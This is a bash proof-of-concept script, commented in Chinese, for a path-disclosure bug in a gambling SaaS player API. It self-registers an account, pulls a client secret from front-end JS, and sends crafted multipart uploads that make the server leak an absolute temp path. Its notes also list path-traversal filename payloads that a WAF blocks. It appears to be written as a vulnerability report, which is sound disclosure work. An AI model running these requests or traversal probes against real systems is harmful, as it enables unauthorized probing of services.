#!/usr/bin/env bash
# saas-pro 系博彩 SaaS 玩家端：充值凭证确认接口 multipart 分支异常回显绝对路径
# 复现要点：普通自注册玩家即可，无需实名/KYC/充值；multipart 的 Content-Type 不能带 charset
set -u

T="https://<TARGET_HOST>"          # 主站或同源站（须与前端 H5 同后端）
BASIC='Basic <base64("h5:<secret>")>'   # 客户端标识从主站 H5 混淆 JS 的 $p() 现取，勿写死
U="<自建用户名>"; P="<自建口令>"

C=(--noproxy '*' -sk --http2 --tlsv1.2 -m 30)

# ── 0) 免费自注册普通玩家（regType=1 明文 JSON，无审核、无实名、无短信）
curl "${C[@]}" "$T/api/saas-pro-client-account-openapi/cash/h5/reg/player" \
  -H 'Content-Type: application/json;charset=UTF-8' \
  --data "{\"regType\":\"1\",\"username\":\"$U\",\"password\":\"$P\",\"advicePage\":\"0\"}"
# 期望 200 {"code":200,"success":true,"msg":"操作成功"}

# ── 1) 登录取玩家 bearer；Identity-Type: player 不可省（缺则恒回 20105 无效的身份类型）
TOK=$(curl "${C[@]}" "$T/api/saas-auth/oauth/token" \
  -H "Authorization: $BASIC" \
  -H 'Identity-Type: player' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode 'grant_type=password' \
  --data-urlencode "username=$U" \
  --data-urlencode "password=$P" \
  --data-urlencode 'scope=all' \
  --data-urlencode 'device-type=1' \
  | sed -n 's/.*"access_token":"\([^"]*\)".*/\1/p')
echo "[*] token=${TOK:0:24}..."

# ── 2) 基线：该前缀真实挂载，404 由应用自身返回（排除网关伪造 500）
curl "${C[@]}" "$T/api/saas-player/pc/zzznotexist$$" \
  -H "Authorization: $BASIC" -H "Saas-Auth: bearer $TOK" -H 'Identity-Type: player' \
  -H 'Content-Type: application/json;charset=UTF-8' -d '{}'
# 期望 200 {"code":404,"success":false,"data":"","msg":"No handler found for POST /zzznotexist<rand>"}

# ── 3) 主证据：multipart 分支（关键：Content-Type 不带 charset）
printf '\x89PNG\r\n\x1a\n' > tiny.png
for i in 1 2 3 4; do
  curl "${C[@]}" "$T/api/saas-player/pc/wallet/voucher/confirm" \
    -H "Authorization: $BASIC" -H "Saas-Auth: bearer $TOK" -H 'Identity-Type: player' \
    -F "orderDepositId=2119754200866004992" \
    -F "type=2" \
    -F "file=@tiny.png;filename=a.png"
  echo
  sleep 2
done
# 期望（每次）：HTTP 500
# {"msg":"java.nio.file.AccessDeniedException: /data/tmp/undertow<19位数字>upload","code":500,"data":"","success":false}
# 判据：① msg 里逐字含 java.nio.file.AccessDeniedException ② 路径前缀 /data/tmp/ ③ 文件名形如 undertow###########upload
#       ④ 四次随机号各不相同（运行时临时文件，非固定串）

# ── 4) 真假分叉：显式声明 charset → 走框架 ContentTypeParser 分支，回 200/415，不落盘
#    证明上面的 500 是确定性代码路径，不是网关抖动
curl "${C[@]}" "$T/api/saas-player/pc/wallet/voucher/confirm" \
  -H "Authorization: $BASIC" -H "Saas-Auth: bearer $TOK" -H 'Identity-Type: player' \
  -H 'Content-Type: multipart/form-data;charset=UTF-8; boundary=----i51247X' \
  -F "orderDepositId=2119754200866004992" -F "type=2" -F "file=@tiny.png;filename=a.png"
# 期望 200 {"code":415,"success":false,"data":{},"msg":"Content type 'multipart/form-data;charset=UTF-8;boundary=...' not supported"}

# ── 5) JSON 分支对照：不泄露路径（说明泄露为 multipart 分支专属）
curl "${C[@]}" "$T/api/saas-player/pc/wallet/voucher/confirm" \
  -H "Authorization: $BASIC" -H "Saas-Auth: bearer $TOK" -H 'Identity-Type: player' \
  -H 'Content-Type: application/json;charset=UTF-8' \
  -d '{"orderDepositId":"2119754200866004992","type":2}'
# 期望 200 业务 JSON（约 77B「上传失败，请联系客服」级），不含 /data/tmp 与异常类名

# ── 6) 边界（别浪费包）：filename 侧路径穿越全部被 WAF 前置拦截
#    ../、..\、..%2f、filename*=UTF-8''..%2F、quoted-pair 五类载体实测均 403 + SafeLine 拦截页（14921B，14~16s）
#    良性对照 a/b.png、1200 字符超长 filename 均为 415 未被拦 ⇒ WAF 判据是 ".." 序列本身
#    因此「filename 是否被拼进临时路径」在应用层从未被问到，属被墙 ≠ 阴性；不要据此上报路径穿越。
#    唯一越过 WAF 的注入是把穿越串放进 multipart 的 name 字段 → 仍回同一 /data/tmp/undertow<随机>upload 骨架、无注入段（弱证据）。

# ── 7) 证伪条件（若命中则本条不成立）
#    · JSON 分支同样回显 /data/tmp 路径
#    · 去掉 multipart 的 file 段后仍回 500（实测无 file 段回 415）
#    · 同一请求重复多次，路径里出现 filename 的字符片段（实测 4 次均为独立 19 位纯数字）